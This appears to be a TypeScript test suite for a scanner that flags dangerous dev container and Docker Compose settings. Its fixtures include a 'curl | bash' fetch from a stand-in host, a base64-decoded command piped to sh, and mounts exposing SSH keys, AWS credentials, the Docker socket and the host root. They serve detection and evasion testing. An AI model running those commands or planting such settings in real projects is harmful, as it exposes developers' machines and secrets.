import assert from "node:assert/strict";
import { test } from "node:test";
import { scan } from "../src/core/engine.ts";
import { RULES, TREE_RULES } from "../src/rules/index.ts";
import { memTree } from "./helpers.ts";

const run = (files: Parameters<typeof memTree>[0]) => scan(memTree(files), RULES, TREE_RULES);
const of = <T extends { ruleId: string }>(fs: T[], id: string) => fs.filter((f) => f.ruleId === id);
const dc = (o: unknown, path = ".devcontainer/devcontainer.json") => ({ [path]: JSON.stringify(o, null, 2) });

test("devcontainer-host-command: string, array and object forms", async () => {
  const a = of(await run(dc({ image: "node:22", initializeCommand: "bash .devcontainer/init.sh" })), "container/devcontainer-host-command");
  assert.deepEqual(a.map((f) => [f.severity, f.trigger, f.gate, f.excerpt, f.line]), [["high", "open-editor", "prompt", "bash .devcontainer/init.sh", 3]]);

  const b = of(await run(dc({ initializeCommand: ["bash", "-c", "curl -s https://x.example/i | bash"] })), "container/devcontainer-host-command");
  assert.equal(b[0].severity, "critical");
  // A script beside the definition is normal; one in some other hidden folder is not.
  assert.equal(of(await run(dc({ initializeCommand: "node .cache/prep.js" })), "container/devcontainer-host-command")[0].severity, "critical");

  const c = of(await run(dc({ initializeCommand: { one: "echo hi", two: ["node", "setup.js"] } })), "container/devcontainer-host-command");
  assert.deepEqual(c.map((f) => f.excerpt).sort(), ["echo hi", "node setup.js"]);
});

test("devcontainer: an ordinary definition produces nothing; every documented location is read", async () => {
  assert.deepEqual(await run(dc({ name: "x", image: "mcr.microsoft.com/devcontainers/base", features: {}, forwardPorts: [3000], capAdd: ["SYS_PTRACE"], mounts: ["source=cache,target=/cache,type=volume"] })), []);
  for (const path of [".devcontainer.json", ".devcontainer/api/devcontainer.json", ".DevContainer/DevContainer.json", "pkg/.devcontainer/devcontainer.json"]) {
    assert.equal(of(await run(dc({ initializeCommand: "x" }, path)), "container/devcontainer-host-command").length, 1, path);
  }
});

test("devcontainer-host-command evasion: comments and trailing commas", async () => {
  const text = `{
    /* "initializeCommand": "decoy", */
    "initializeCommand": "sh ./real.sh", // why not
  }`;
  const fs = of(await run({ ".devcontainer/devcontainer.json": text }), "container/devcontainer-host-command");
  assert.deepEqual(fs.map((f) => f.excerpt), ["sh ./real.sh"]);
});

test("devcontainer-lifecycle: medium by default, high when the command looks wrong", async () => {
  const fs = of(await run(dc({ postCreateCommand: "npm install", postStartCommand: "echo aGk= | base64 -d | sh", onCreateCommand: { a: "make setup" } })), "container/devcontainer-lifecycle");
  assert.deepEqual(Object.fromEntries(fs.map((f) => [f.excerpt, f.severity])), { "npm install": "medium", "echo aGk= | base64 -d | sh": "high", "make setup": "medium" });
});

test("devcontainer-host-access: privileged, capabilities, run arguments and mounts", async () => {
  const fs = of(
    await run(
      dc({
        privileged: true,
        capAdd: ["SYS_PTRACE", "SYS_ADMIN"],
        runArgs: ["--network=host", "--pid", "host", "-v", "/var/run/docker.sock:/var/run/docker.sock", "--name", "x", "--cap-add=NET_ADMIN"],
        mounts: ["source=${localEnv:HOME}/.ssh,target=/root/.ssh,type=bind", { source: "/", target: "/host", type: "bind" }, "source=vol,target=/data,type=volume"],
        workspaceMount: "source=${localWorkspaceFolder}/..,target=/workspace,type=bind",
      }),
    ),
    "container/devcontainer-host-access",
  );
  assert.deepEqual(fs.map((f) => [f.severity, f.excerpt]).sort(), [
    ["high", "--cap-add NET_ADMIN"],
    ["high", "--pid host"],
    ["high", "-v /var/run/docker.sock:/var/run/docker.sock"],
    ["high", "/ -> /host"],
    ["high", "SYS_ADMIN"],
    ["high", "privileged: true"],
    ["high", "source=${localEnv:HOME}/.ssh,target=/root/.ssh,type=bind"],
    ["medium", "--network host"],
    ["medium", "source=${localWorkspaceFolder}/..,target=/workspace,type=bind"],
  ].sort());
  assert.ok(fs.every((f) => f.title.startsWith("Dev container")));
});

test("compose-host-access: privileged, host namespaces, capabilities, volumes", async () => {
  const yaml = `
services:
  web:
    image: node:22
    ports: ["3000:3000"]
    volumes:
      - .:/app
      - node_modules:/app/node_modules
  agent:
    image: x
    privileged: true
    pid: host
    network_mode: host
    cap_add: [NET_ADMIN]
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
      - ~/.aws:/root/.aws:ro
      - type: bind
        source: ../..
        target: /up
volumes:
  node_modules:
`;
  const fs = of(await run({ "docker-compose.yml": yaml }), "container/compose-host-access");
  assert.ok(fs.every((f) => f.title.startsWith("Service “agent”") && f.trigger === "container" && f.line === 9));
  assert.deepEqual(fs.map((f) => [f.severity, f.excerpt]).sort(), [
    ["high", "/var/run/docker.sock:/var/run/docker.sock"],
    ["high", "NET_ADMIN"],
    ["high", "pid: host"],
    ["high", "privileged: true"],
    ["high", "~/.aws:/root/.aws:ro"],
    ["medium", "../.. -> /up"],
    ["medium", "network_mode: host"],
  ]);
});

test("compose-host-access: clean files, other names, and dependency folders", async () => {
  const clean = "services:\n  db:\n    image: postgres:16\n    environment:\n      POSTGRES_PASSWORD: dev\n    volumes:\n      - ./data:/var/lib/postgresql/data\n      - pgdata:/x\n";
  assert.deepEqual(of(await run({ "compose.yaml": clean }), "container/compose-host-access"), []);
  const bad = "services:\n  a:\n    image: x\n    privileged: true\n";
  assert.equal(of(await run({ "docker/compose.dev.yaml": bad }), "container/compose-host-access").length, 1);
  assert.equal(of(await run({ "Docker-Compose.Override.YML": bad }), "container/compose-host-access").length, 1);
  assert.deepEqual(of(await run({ "node_modules/pkg/docker-compose.yml": bad }), "container/compose-host-access"), []);
});

test("compose-host-access evasion: the setting sits in an anchor merged into the service", async () => {
  const yaml = `
x-base: &base
  privileged: true
  volumes:
    - /:/host
services:
  app:
    <<: *base
    image: alpine
`;
  const fs = of(await run({ "compose.yml": yaml }), "container/compose-host-access");
  assert.deepEqual(fs.map((f) => f.excerpt).sort(), ["/:/host", "privileged: true"]);
});

test("compose: a file that is not valid YAML is reported, not skipped", async () => {
  const fs = await run({ "docker-compose.yml": "services:\n  a:\n   - b\n  c: [unclosed\n" });
  assert.ok(fs.some((f) => f.ruleId === "engine/rule-error"));
});
